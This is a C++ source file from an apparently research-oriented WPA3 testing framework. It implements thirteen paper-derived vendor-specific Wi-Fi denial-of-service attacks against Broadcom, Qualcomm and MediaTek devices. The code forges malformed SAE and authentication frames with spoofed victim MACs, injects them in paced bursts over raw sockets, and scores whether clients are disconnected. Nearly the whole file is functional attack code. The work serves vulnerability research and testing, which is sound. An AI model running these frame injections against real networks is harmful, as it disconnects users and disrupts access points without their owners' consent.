#include "attacks/DoS_hard/vendor_specific/vendor_specific.h"
#include <algorithm>
#include <cerrno>
#include <chrono>
#include <limits>
#include <optional>
#include <random>
#include <string>
#include <vector>
#include "attacks/DoS_hard/cookie_guzzler/cookie_guzzler.h"
#include "attacks/DoS_hard/dos_helpers.h"
#include "attacks/DoS_hard/dos_results.h"
#include "attacks/DoS_soft/bl0ck/bl0ck.h"
#include "attacks/components/setup_connections.h"
#include "config/RunStatus.h"
#include "ex_program/hostapd/hostapd_helper.h"
#include "interrupt.h"
#include "logger/log.h"
#include "logger/log_util.h"
#include "net_parser/byte_order.h"
#include "net_parser/channel_defs.h"
#include "net_parser/dot11/dot11_defs.h"
#include "net_parser/radiotap_defs.h"
#include "net_parser/sae_defs.h"
#include "observer/resource_checker.h"
#include "system/hw_capabilities.h"
#include "system/wifi_channel.h"
#include "visual/result_helper.h"
using namespace std;
using namespace chrono;

namespace wpa3_tester::vendor_specific {
// ---------------------------------------------------------------------------
// Paper Section 6 -- vendor specific DoS cases.
//
//  I    denial of Internet             single SAE Commit, victim STA MAC
//  II   bad auth algorithm             Broadcom
//  III  bad status code                Broadcom
//  IV   bad send-confirm               Broadcom
//  V    empty frame                    Broadcom
//  VI   radio confusion                Broadcom, two-phase / cross-band
//  VII  back to the future             WPA2 AP + WPA3 Commit frames
//  VIII bad auth algorithm revisited   Qualcomm
//  IX   bad sequence number            Qualcomm
//  X    bad auth body                  Qualcomm (empty / payload variant)
//  XI   sequence + status fuzz         Qualcomm
//  XII  bursty auth                    MediaTek  <-- DIR-2150 A1 (MT76)
//  XIII radio confusion revisited      MediaTek  <-- DIR-2150 A1 (MT76)
//
// The source MAC of every attack frame is the victim STA (except case VII
// phase 1, where the paper uses random MACs).  All frames are injected as
// raw radiotap+802.11 frames so the driver cannot rewrite addr2.
// ---------------------------------------------------------------------------
// Paper-specific field values that have no named constant in net_parser.
constexpr uint16_t DEFAULT_BAD_AUTH_ALG = static_cast<uint16_t>(dot11::AUTH_ALG_FILS) + 1; // 5; first value above FILS
constexpr uint16_t DEFAULT_BAD_STATUS = sae_defs::STATUS_UNSUPPORTED_GROUP;
constexpr uint16_t DEFAULT_BAD_SEND_CONFIRM = 0x1111;
constexpr uint16_t INVALID_AUTH_SEQ = 3;
constexpr uint16_t BAD_ALGO_MIN = 7;
constexpr uint16_t BAD_BODY_ALGO_MIN = dot11::AUTH_ALG_SHARED_KEY;
constexpr uint16_t BURSTY_AUTH_ALGO_MIN = dot11::AUTH_ALG_SHARED_KEY;
constexpr uint16_t BURSTY_AUTH_ALGO_MAX = dot11::AUTH_ALG_FILS;
constexpr uint16_t FUZZ_SEQ_MIN = 0;
constexpr uint16_t FUZZ_SEQ_MAX = 1;
constexpr uint16_t FUZZ_STATUS_MIN = 1;
constexpr uint16_t FUZZ_STATUS_MAX = 11;
constexpr int FUZZ_STATUS_STEP_FRAMES = 100;
// Cases VIII and X: how many frames with a random invalid auth algorithm are
// generated per victim STA.  Not a protocol value -- just enough samples to
// cover the 7..65535 range; override with attack_config.random_algo_frames.
constexpr int DEFAULT_RANDOM_ALGO_FRAMES = 32;

struct Config {
	int case_id = 0;
	string variant;
	int attack_time_sec = 60;
	size_t burst_size = 0;
	size_t frames_per_second_limit = 1000;
	int inter_frame_gap_us = 0;
	int pause_ms = 0;
	string target_mac;
	int attacker_channel = 0;
	bool use_connected_stas = true;
	string target_sta_mac;
	bool capture_sae = true;
	sae_defs::SaeGroup sae_group = sae_defs::P256;
	int algo = 0;
	int random_algo_frames = DEFAULT_RANDOM_ALGO_FRAMES;
	int status_code = 0;
	int send_confirm = DEFAULT_BAD_SEND_CONFIRM;
	int send_interval_ms = 30'000;
	int phase1_sec = 0;
	string phase1_target_mac;
	int phase1_channel = 0;
	int phase2_interval_ms = 50;
};

struct Context {
	MacAddr bssid;
	vector<MacAddr> stas;
	sae_helper::SAEPair sae;
};

mt19937 &rng() {
	thread_local mt19937 gen(random_device{}());
	return gen;
}

uint8_t rand_u8() { return static_cast<uint8_t>(uniform_int_distribution(0, 255)(rng())); }

size_t default_burst_size(const int case_id) {
	switch(case_id) {
	case 6: return 128;
	case 12: return 25;
	default: return 64; // includes case 13
	}
}

Config read_config(const RunStatus &rs) {
	const auto &a = rs.config().at("attack_config");
	Config c;
	c.case_id = a.value("case", 0);
	c.variant = a.value("variant", string{});
	c.attack_time_sec = a.value("attack_time_sec", 60);
	c.burst_size = static_cast<size_t>(a.value("burst_size", static_cast<int>(default_burst_size(c.case_id))));
	c.frames_per_second_limit = static_cast<size_t>(a.value("frames_per_second_limit", 1000));
	c.inter_frame_gap_us = a.value("inter_frame_gap_us", 0);
	c.pause_ms = a.value("pause_ms", 0);
	c.target_mac = a.value("target_mac", string{});
	c.attacker_channel = a.value("attacker_channel", 0);
	c.use_connected_stas = a.value("use_connected_stas", true);
	c.target_sta_mac = a.value("target_sta_mac", string{});
	c.capture_sae = a.value("capture_sae", true);
	c.sae_group = static_cast<sae_defs::SaeGroup>(a.value("sae_group", static_cast<int>(sae_defs::P256)));
	c.algo = a.value("algo", 0);
	c.random_algo_frames = a.value("random_algo_frames", DEFAULT_RANDOM_ALGO_FRAMES);
	c.status_code = a.value("status_code", 0);
	c.send_confirm = a.value("send_confirm", DEFAULT_BAD_SEND_CONFIRM);
	c.send_interval_ms = a.value("send_interval_ms", 30'000);
	c.phase1_sec = a.value("phase1_sec", 0);
	c.phase1_target_mac = a.value("phase1_target_mac", string{});
	c.phase1_channel = a.value("phase1_channel", 0);
	c.phase2_interval_ms = a.value("phase2_interval_ms", 50);
	if(c.case_id < 1 || c.case_id > 13) { throw run_err("vendor_specific: attack_config.case must be 1..13"); }
	if(c.frames_per_second_limit == 0) { c.frames_per_second_limit = 1; }
	if(c.burst_size == 0) { c.burst_size = default_burst_size(c.case_id); }
	if(c.random_algo_frames < 1) { throw run_err("vendor_specific: attack_config.random_algo_frames must be >= 1"); }
	if(c.sae_group != sae_defs::P256 && c.sae_group != sae_defs::P384 && c.sae_group != sae_defs::P521) {
		throw run_err("vendor_specific: sae_group must be 19, 20 or 21");
	}
	return c;
}

bool case_needs_sae(const int case_id) {
	return case_id == 1 || case_id == 6 || case_id == 7 || case_id == 9 || case_id == 10 || case_id == 13;
}

Channel make_channel(const int ch) {
	const WifiBand band = ch <= dot11::CH_2_4_MAX ? WifiBand::BAND_2_4 : WifiBand::BAND_5;
	return Channel{ static_cast<uint8_t>(ch), band, nullopt };
}

void add_unique(vector<MacAddr> &v, const MacAddr &mac) {
	if(mac == MacAddr()) { return; }
	if(ranges::find(v, mac) == v.end()) { v.push_back(mac); }
}

vector<MacAddr> collect_target_stas(RunStatus &rs, const Config &c) {
	vector<MacAddr> stas;
	if(!c.target_sta_mac.empty()) {
		stas.emplace_back(c.target_sta_mac);
		return stas;
	}
	// The configured client is always a valid victim.
	if(const auto client = rs.actor("client")) {
		try {
			add_unique(stas, MacAddr(client->get(SK::mac)));
		} catch(const exception &e) { log(LogLevel::DEBUG, "vendor_specific: client MAC not available: {}", e.what()); }
	}
	// Prefer every associated STA reported by a whitebox AP (paper: victim STAs).
	if(c.use_connected_stas) {
		const ActorPtr ap = rs.get_actor("ap");
		if(ap->is_external_WB()) {
			try {
				for(const auto &mac: dos_helpers::get_connected_stas(rs)) { add_unique(stas, mac); }
			} catch(const exception &e) {
				log(LogLevel::WARNING, "vendor_specific: cannot list connected STAs: {}", e.what());
			}
		}
	}
	if(stas.empty()) { throw run_err("vendor_specific: no target STA MAC (configure client or target_sta_mac)"); }
	return stas;
}

sae_helper::SAEPair resolve_sae(RunStatus &rs, const ActorPtr &attacker, const ActorPtr &ap, const MacAddr &ap_mac,
	const sae_defs::SaeGroup group, const bool capture) {
	if(!capture) {
		log(LogLevel::INFO, "vendor_specific: capture_sae=false, using generated SAE points (group {})", group);
		return cookie_guzzler::make_probe_pair(group);
	}
	const Channel ap_ch = ap->get_channel();
	if(ap_ch.ch_num != 0) { attacker->set_mon_channel(ap_ch); }
	if(const auto gc = rs.actor("get_commit")) {
		string ssid = ap->get_or(SK::ssid, "");
		if(ssid.empty()) {
			try {
				ssid = hostapd::get_ssid(rs, "ap");
			} catch(...) {}
		}
		if(ssid.empty()) {
			if(const auto client = rs.actor("client")) { ssid = (*client)[SK::ssid].value_or(""); }
		}
		if(!ssid.empty() && gc->get(SK::iface) != attacker->get(SK::iface)) {
			try {
				if(auto pair = cookie_guzzler::get_commit_values(
					   rs, gc->get(SK::iface), attacker->get(SK::iface), ssid, ap_mac, 30, group)) {
					log(LogLevel::INFO, "vendor_specific: captured SAE commit (group {})", group);
					return *pair;
				}
			} catch(const exception &e) { log(LogLevel::WARNING, "vendor_specific: SAE capture failed: {}", e.what()); }
		}
	}
	log(LogLevel::WARNING, "vendor_specific: using generated SAE points (group {}) instead of captured commit", group);
	return cookie_guzzler::make_probe_pair(group);
}

vector<uint8_t> sae_body(const sae_helper::SAEPair &sae) {
	vector<uint8_t> body;
	body.reserve(sizeof(uint16_t) + sae.scalar.size() + sae.element.size());
	const auto group = byte_order::to_le(static_cast<uint16_t>(sae.group_id));
	body.insert(body.end(), group.begin(), group.end());
	body.insert(body.end(), sae.scalar.begin(), sae.scalar.end());
	body.insert(body.end(), sae.element.begin(), sae.element.end());
	return body;
}

vector<uint8_t> confirm_body(const uint16_t send_confirm, const sae_defs::SaeGroup group) {
	// fixed SAE Confirm body: Send-Confirm (2) + Confirm token for the SAE group
	const size_t token_len = sae_defs::group_params.at(group).scalar_len;
	vector<uint8_t> body;
	body.reserve(sizeof(uint16_t) + token_len);
	const auto send_confirm_bytes = byte_order::to_le(send_confirm);
	body.insert(body.end(), send_confirm_bytes.begin(), send_confirm_bytes.end());
	for(size_t i = 0; i < token_len; ++i) { body.push_back(rand_u8()); }
	return body;
}

frame_raw_t make_auth(const MacAddr &bssid, const MacAddr &sta, const uint16_t algo, const uint16_t seq,
	const uint16_t status, const vector<uint8_t> *body) {
	auto auth = dot11::make_auth(bssid,
		sta,
		bssid,
		static_cast<dot11::AuthAlg>(algo),
		static_cast<dot11::AuthSeq>(seq),
		static_cast<dot11::Status>(status));
	if(body) { auth.insert(auth.end(), body->begin(), body->end()); }
	frame_raw_t out(radiotap::TX_INJECT_HDR.begin(), radiotap::TX_INJECT_HDR.end());
	out.insert(out.end(), auth.begin(), auth.end());
	return out;
}

// mac80211 duplicate detection silently drops frames with a repeated sequence
// number, so every injected frame gets a fresh 12-bit sequence counter.
void set_seq_num(frame_raw_t &frame, const uint16_t seq) {
	const uint16_t rt_len = radiotap::get_rt_len(frame);
	const size_t off = static_cast<size_t>(rt_len) + offsetof(dot11::MgmtHdr, seq_ctl);
	if(off > frame.size() || sizeof(uint16_t) > frame.size() - off) { return; }
	const auto sc = dot11::make_seq_ctl(seq);
	byte_order::store_le(frame, off, sc);
}

vector<frame_raw_t> build_variants(const Config &c, const Context &ctx) {
	vector<frame_raw_t> out;
	const auto &bssid = ctx.bssid;
	const auto &stas = ctx.stas;
	const auto sae = sae_body(ctx.sae);
	const uint16_t algo = c.algo > 0 ? static_cast<uint16_t>(c.algo) : DEFAULT_BAD_AUTH_ALG;
	switch(c.case_id) {
	case 1:
	case 6:
	case 7:
	case 13:
		// SAE Commit with valid group/scalar/element, source = victim STA.
		for(const auto &sta: stas) {
			out.push_back(
				make_auth(bssid, sta, dot11::AUTH_ALG_SAE, sae_defs::SAE_COMMIT_SEQ, dot11::STATUS_SUCCESS, &sae));
		}
		break;
	case 2:
		// Broadcom: auth algorithm is any value != 3.
		for(const auto &sta: stas) {
			out.push_back(make_auth(bssid, sta, algo, sae_defs::SAE_COMMIT_SEQ, dot11::STATUS_SUCCESS, nullptr));
		}
		break;
	case 3: {
		// Broadcom: SAE Confirm with invalid status code.
		const uint16_t status = c.status_code > 0 ? static_cast<uint16_t>(c.status_code) : DEFAULT_BAD_STATUS;
		const auto body = confirm_body(0, c.sae_group);
		for(const auto &sta: stas) {
			out.push_back(make_auth(bssid, sta, dot11::AUTH_ALG_SAE, sae_defs::SAE_CONFIRM_SEQ, status, &body));
		}
		break;
	}
	case 4: {
		// Broadcom: SAE Confirm with invalid Send-Confirm counter.
		const auto body = confirm_body(static_cast<uint16_t>(c.send_confirm), c.sae_group);
		for(const auto &sta: stas) {
			out.push_back(
				make_auth(bssid, sta, dot11::AUTH_ALG_SAE, sae_defs::SAE_CONFIRM_SEQ, dot11::STATUS_SUCCESS, &body));
		}
		break;
	}
	case 5:
		// Broadcom: empty SAE Confirm (no Send-Confirm/Confirm token).
		for(const auto &sta: stas) {
			out.push_back(
				make_auth(bssid, sta, dot11::AUTH_ALG_SAE, sae_defs::SAE_CONFIRM_SEQ, dot11::STATUS_SUCCESS, nullptr));
		}
		break;
	case 8:
		// Qualcomm: 0 or 7..65535 auth algorithm, open/SAE transaction numbers.
		for(const auto &sta: stas) {
			out.push_back(
				make_auth(bssid, sta, dot11::AUTH_ALG_OPEN, dot11::AUTH_SEQ_REQ, dot11::STATUS_SUCCESS, nullptr));
			for(int i = 0; i < c.random_algo_frames; ++i) {
				const auto a = static_cast<uint16_t>(
					uniform_int_distribution<int>(BAD_ALGO_MIN, numeric_limits<uint16_t>::max())(rng()));
				out.push_back(make_auth(bssid, sta, a, dot11::AUTH_SEQ_REQ, dot11::STATUS_SUCCESS, nullptr));
			}
		}
		break;
	case 9:
		// Qualcomm: bad sequence number (3) for open and SAE auth.
		for(const auto &sta: stas) {
			out.push_back(
				make_auth(bssid, sta, dot11::AUTH_ALG_OPEN, INVALID_AUTH_SEQ, dot11::STATUS_SUCCESS, nullptr));
			out.push_back(make_auth(bssid, sta, dot11::AUTH_ALG_SAE, INVALID_AUTH_SEQ, dot11::STATUS_SUCCESS, &sae));
		}
		break;
	case 10: {
		// Qualcomm: bad auth body. variant=payload appends a SAE-like body.
		const bool with_payload = c.variant == "payload";
		for(const auto &sta: stas) {
			for(int i = 0; i < c.random_algo_frames; ++i) {
				const auto a = static_cast<uint16_t>(
					uniform_int_distribution<>(BAD_BODY_ALGO_MIN, numeric_limits<uint16_t>::max())(rng()));
				out.push_back(make_auth(
					bssid, sta, a, dot11::AUTH_SEQ_REQ, dot11::STATUS_SUCCESS, with_payload ? &sae : nullptr));
			}
		}
		break;
	}
	case 11: {
		// Qualcomm: two rounds, seq 0/1, status increments every 100 frames 1..11.
		for(uint16_t seq = FUZZ_SEQ_MIN; seq <= FUZZ_SEQ_MAX; ++seq) {
			for(uint16_t status = FUZZ_STATUS_MIN; status <= FUZZ_STATUS_MAX; ++status) {
				for(int i = 0; i < FUZZ_STATUS_STEP_FRAMES; ++i) {
					out.push_back(make_auth(bssid, stas.front(), dot11::AUTH_ALG_OPEN, seq, status, nullptr));
				}
			}
		}
		break;
	}
	case 12:
		// MediaTek: auth algorithm 1..4, bursty. Any auth method (WPA/WPA2/WPA3).
		for(const auto &sta: stas) {
			for(uint16_t a = BURSTY_AUTH_ALGO_MIN; a <= BURSTY_AUTH_ALGO_MAX; ++a) {
				out.push_back(make_auth(bssid, sta, a, dot11::AUTH_SEQ_REQ, dot11::STATUS_SUCCESS, nullptr));
			}
		}
		break;
	default: throw run_err("vendor_specific: unhandled case {}", c.case_id);
	}
	if(out.empty()) { throw run_err("vendor_specific: no frames built for case {}", c.case_id); }
	return out;
}

// Use a blocking sendto() so the kernel applies backpressure when the USB/
// mt76x2u TX queue is full instead of returning EAGAIN and dropping frames.
void raw_send(const int fd, const sockaddr_ll &addr, const frame_raw_t &frame) {
	for(;;) {
		const auto sent =
			sendto(fd, frame.data(), frame.size(), 0, reinterpret_cast<const sockaddr *>(&addr), sizeof(addr));
		if(sent >= 0) { return; }
		const int err = errno;
		if(err == EINTR) {
			if(g_interrupted) { throw interrupted_err("vendor_specific sendto interrupted"); }
			continue;
		}
		// Queue/QoS backpressure can still surface as EAGAIN/ENOBUFS; wait a
		// little and retry rather than dropping the frame.
		// On Linux EAGAIN and EWOULDBLOCK are the same value.
		if(err == EAGAIN || err == ENOBUFS) {
			interruptible_sleep(milliseconds(1));
			continue;
		}
		throw run_err("vendor_specific: sendto failed: {}", std::strerror(err));
	}
}

long long send_bursts(const int fd, const sockaddr_ll &addr, const vector<frame_raw_t> &variants, const Config &c,
	const int attack_time_sec) {
	if(attack_time_sec <= 0 || variants.empty()) { return 0; }
	const auto start = steady_clock::now();
	const auto end = start + seconds(attack_time_sec);
	long long sent = 0;
	size_t variant = 0;
	uint16_t seq = 0;
	long long next_log = 0;
	while(steady_clock::now() < end) {
		if(g_interrupted) { throw interrupted_err("vendor_specific burst loop"); }
		for(size_t i = 0; i < c.burst_size; ++i) {
			frame_raw_t frame = variants[variant++ % variants.size()];
			set_seq_num(frame, seq++);
			raw_send(fd, addr, frame);
			++sent;
			if(c.inter_frame_gap_us > 0) { interruptible_sleep(microseconds(c.inter_frame_gap_us), false); }
		}
		const auto pace_target = start + microseconds(sent * 1'000'000 / c.frames_per_second_limit);
		if(const auto now = steady_clock::now(); now < pace_target) {
			interruptible_sleep(duration_cast<microseconds>(pace_target - now), false);
		}
		if(c.pause_ms > 0) { interruptible_sleep(milliseconds(c.pause_ms), false); }
		if(sent >= next_log) {
			log(LogLevel::DEBUG, "vendor_specific case {}: {} frames sent", c.case_id, sent);
			next_log += 10'000;
		}
	}
	return sent;
}

// Case I: one spoofed SAE Commit per victim STA every send_interval_ms.
long long send_periodic(const int fd, const sockaddr_ll &addr, const vector<frame_raw_t> &variants, const Config &c) {
	const auto start = steady_clock::now();
	const auto end = start + seconds(c.attack_time_sec);
	long long sent = 0;
	uint16_t seq = 0;
	while(steady_clock::now() < end) {
		if(g_interrupted) { throw interrupted_err("vendor_specific periodic loop"); }
		for(const auto &v: variants) {
			frame_raw_t frame = v;
			set_seq_num(frame, seq++);
			raw_send(fd, addr, frame);
			++sent;
		}
		const auto now = steady_clock::now();
		if(now >= end) { break; }
		const auto pause = milliseconds(c.send_interval_ms);
		if(now + pause >= end) { break; }
		interruptible_sleep(pause, false);
	}
	return sent;
}

// Case VII: overload a WPA2 AP with random-MAC SAE Commits, then disconnect
// the victim STA with single spoofed frames carrying its MAC.
long long send_case7(const int fd, const sockaddr_ll &addr, const Context &ctx, const Config &c) {
	const auto sae = sae_body(ctx.sae);
	const auto start = steady_clock::now();
	const auto end = start + seconds(c.attack_time_sec);
	const int phase1_sec = c.phase1_sec > 0 ? c.phase1_sec : max(1, c.attack_time_sec / 2);
	const auto phase1_end = min(start + seconds(phase1_sec), end);
	long long sent = 0;
	uint16_t seq = 0;
	vector<frame_raw_t> stas_frames;
	stas_frames.reserve(ctx.stas.size());
	for(const auto &sta: ctx.stas) {
		stas_frames.push_back(
			make_auth(ctx.bssid, sta, dot11::AUTH_ALG_SAE, sae_defs::SAE_COMMIT_SEQ, dot11::STATUS_SUCCESS, &sae));
	}
	// Phase 1 -- random MACs, bursty.
	while(steady_clock::now() < phase1_end) {
		if(g_interrupted) { throw interrupted_err("vendor_specific case7 phase1"); }
		const auto random_frame = make_auth(ctx.bssid,
			hw_capabilities::rand_mac(),
			dot11::AUTH_ALG_SAE,
			sae_defs::SAE_COMMIT_SEQ,
			dot11::STATUS_SUCCESS,
			&sae);
		for(size_t i = 0; i < c.burst_size; ++i) {
			frame_raw_t frame = random_frame;
			set_seq_num(frame, seq++);
			raw_send(fd, addr, frame);
			++sent;
		}
		const auto pace_target = start + microseconds(sent * 1'000'000 / c.frames_per_second_limit);
		if(const auto now = steady_clock::now(); now < pace_target) {
			interruptible_sleep(duration_cast<microseconds>(pace_target - now), false);
		}
	}
	// Phase 2 -- victim MACs, single frames with a small gap.
	while(steady_clock::now() < end) {
		if(g_interrupted) { throw interrupted_err("vendor_specific case7 phase2"); }
		for(const auto &frame_template: stas_frames) {
			frame_raw_t frame = frame_template;
			set_seq_num(frame, seq++);
			raw_send(fd, addr, frame);
			++sent;
		}
		const auto now = steady_clock::now();
		if(now >= end) { break; }
		const auto pause = milliseconds(c.phase2_interval_ms);
		if(now + pause >= end) { break; }
		interruptible_sleep(pause, false);
	}
	return sent;
}

// Case VI: paper's two-phase radio confusion.  Phase 1 stresses one band,
// phase 2 hits the other band's BSSID; an optional PMF deauth round is left
// to the separate deauth module / observers.
long long send_case6(const int fd, const sockaddr_ll &addr, const ActorPtr &attacker, const Config &c,
	const Context &ctx, const int base_channel) {
	const auto start = steady_clock::now();
	const auto end = start + seconds(c.attack_time_sec);
	long long sent = 0;
	if(c.phase1_sec > 0) {
		const MacAddr bssid1 = c.phase1_target_mac.empty() ? ctx.bssid : MacAddr(c.phase1_target_mac);
		attacker->set_mon_channel(make_channel(c.phase1_channel > 0 ? c.phase1_channel : base_channel));
		Context ctx1 = ctx;
		ctx1.bssid = bssid1;
		const auto variants = build_variants(c, ctx1);
		sent += send_bursts(fd, addr, variants, c, min(c.phase1_sec, c.attack_time_sec));
		const auto elapsed = duration_cast<seconds>(steady_clock::now() - start).count();
		const int remaining = c.attack_time_sec - static_cast<int>(elapsed);
		if(remaining <= 0) { return sent; }
		attacker->set_mon_channel(make_channel(base_channel));
		const auto variants2 = build_variants(c, ctx);
		sent += send_bursts(fd, addr, variants2, c, remaining);
		return sent;
	}
	const auto variants = build_variants(c, ctx);
	const auto remaining = max(0, static_cast<int>(duration_cast<seconds>(end - steady_clock::now()).count()));
	sent += send_bursts(fd, addr, variants, c, remaining);
	return sent;
}

Channel ap_channel(const ActorPtr &ap) {
	Channel ch = ap->get_channel();
	if(ch.ch_num != 0) { return ch; }
	return make_channel(1);
}

void setup_attack(RunStatus &rs) {
	// Case VII targets a WPA2-only AP; WPA2 does not emit the
	// EAPOL-4WAY-HS-COMPLETED marker, so do not wait for it.
	const int case_id = rs.config().at("attack_config").value("case", 0);
	if(case_id == 7) {
		components::client_ap_setup(rs, false);
	} else {
		components::client_ap_setup_t(rs);
	}
}

void run_attack(RunStatus &rs) {
	const Config cfg = read_config(rs);
	const ActorPtr attacker = rs.get_actor("attacker");
	const ActorPtr ap = rs.get_actor("ap");
	const MacAddr ap_mac = ap->get(SK::mac);
	const MacAddr target_bssid = cfg.target_mac.empty() ? ap_mac : MacAddr(cfg.target_mac);
	const int send_channel = cfg.attacker_channel > 0 ? cfg.attacker_channel : ap_channel(ap).ch_num;
	Context ctx;
	ctx.bssid = target_bssid;
	ctx.stas = collect_target_stas(rs, cfg);
	if(case_needs_sae(cfg.case_id)) {
		log(LogLevel::INFO, "vendor_specific: capturing SAE commit for case {}", cfg.case_id);
		ctx.sae = resolve_sae(rs, attacker, ap, ap_mac, cfg.sae_group, cfg.capture_sae);
	}
	const auto variants = build_variants(cfg, ctx);
	log(LogLevel::INFO,
		"vendor_specific case {}: {} victim STA(s), BSSID {}, burst {}",
		cfg.case_id,
		ctx.stas.size(),
		target_bssid.to_string(),
		cfg.burst_size);
	for(const auto &sta: ctx.stas) { log(LogLevel::INFO, "  victim STA: {}", sta.to_string()); }
	attacker->set_mon_channel(make_channel(send_channel));
	auto [fd, sock_addr] = bl0ck_attack::get_unblocking_socket(attacker->get(SK::iface));
	rs.start_observers();
	interruptible_sleep(seconds(rs.config().at("attack_config").value("sleep_before_sec", 10)));
	rs.process_manager.write_log_all(ATTACK_START_tag);
	long long sent = 0;
	switch(cfg.case_id) {
	case 1: sent = send_periodic(fd, sock_addr, variants, cfg); break;
	case 7: sent = send_case7(fd, sock_addr, ctx, cfg); break;
	case 6: sent = send_case6(fd, sock_addr, attacker, cfg, ctx, send_channel); break;
	default: sent = send_bursts(fd, sock_addr, variants, cfg, cfg.attack_time_sec); break;
	}
	rs.process_manager.write_log_all(ATTACK_STOP_tag);
	log(LogLevel::INFO, "vendor_specific case {} finished, {} frames injected", cfg.case_id, sent);
	interruptible_sleep(seconds(rs.config().at("attack_config").value("sleep_after_sec", 10)));
	nlohmann::json result;
	result["vendor_case"] = cfg.case_id;
	result["frames_sent"] = sent;
	result["target_bssid"] = target_bssid.to_string();
	result["send_channel"] = send_channel;
	result["burst_size"] = cfg.burst_size;
	result["attack_time_sec"] = cfg.attack_time_sec;
	vector<string> sta_strings;
	sta_strings.reserve(ctx.stas.size());
	for(const auto &sta: ctx.stas) { sta_strings.push_back(sta.to_string()); }
	result["target_stas"] = sta_strings;
	// Evaluate the attack window before the framework tears the AP down.
	// The client connects during setup, before @START is written, so the
	// "before attack" window starts at the beginning of the client log.
	const auto log_path = rs.combined_log();
	const TimeWindow before_window{ LogTimePoint{}, get_tag_time(log_path, ATTACK_START_tag) };
	const TimeWindow attack_window{ get_tag_time(log_path, ATTACK_START_tag), get_tag_time(log_path, ATTACK_STOP_tag) };
	const TimeWindow after_window{ get_tag_time(log_path, ATTACK_STOP_tag), LogTimePoint{} };
	const TimeWindow full_window{ get_tag_time(log_path, START_tag), LogTimePoint{} };
	bool connected_at_attack_start = true;
	if(const auto client = rs.actor("client"); client && client->get()->is_WB()) {
		const auto connects = get_time_logs(rs, "client", "CTRL-EVENT-CONNECTED", before_window);
		const auto disconnects = get_time_logs(rs, "client", "CTRL-EVENT-DISCONNECTED", before_window);
		connected_at_attack_start = !connects.empty() && (disconnects.empty() || connects.back() > disconnects.back());
	}
	result["client_connected_at_attack_start"] = connected_at_attack_start;
	result["client_disconnected_before_attack"] = visual::helper::get_client_disconnected(rs, before_window);
	result["client_disconnected"] = connected_at_attack_start
		? nlohmann::json(visual::helper::get_client_disconnected(rs, attack_window))
		: nlohmann::json(described_bool{});
	result["client_disconnected_full_run"] = visual::helper::get_client_disconnected(rs, full_window);
	result["client_disconnected_after_attack"] = visual::helper::get_client_disconnected(rs, after_window);
	rs.save_result(result);
}

void stats_attack(const RunStatus &rs) {
	vector<unique_ptr<GraphElements>> elements;
	rs.log_events(elements, { DISCONNECT, CONNECT, TESTER_TAGS });
	observer::resource_checker::create_graph(rs, rs.get_actor("ap").get(SK::source), elements);
	dos_results::add_ack_fail_stats(rs);
}
}
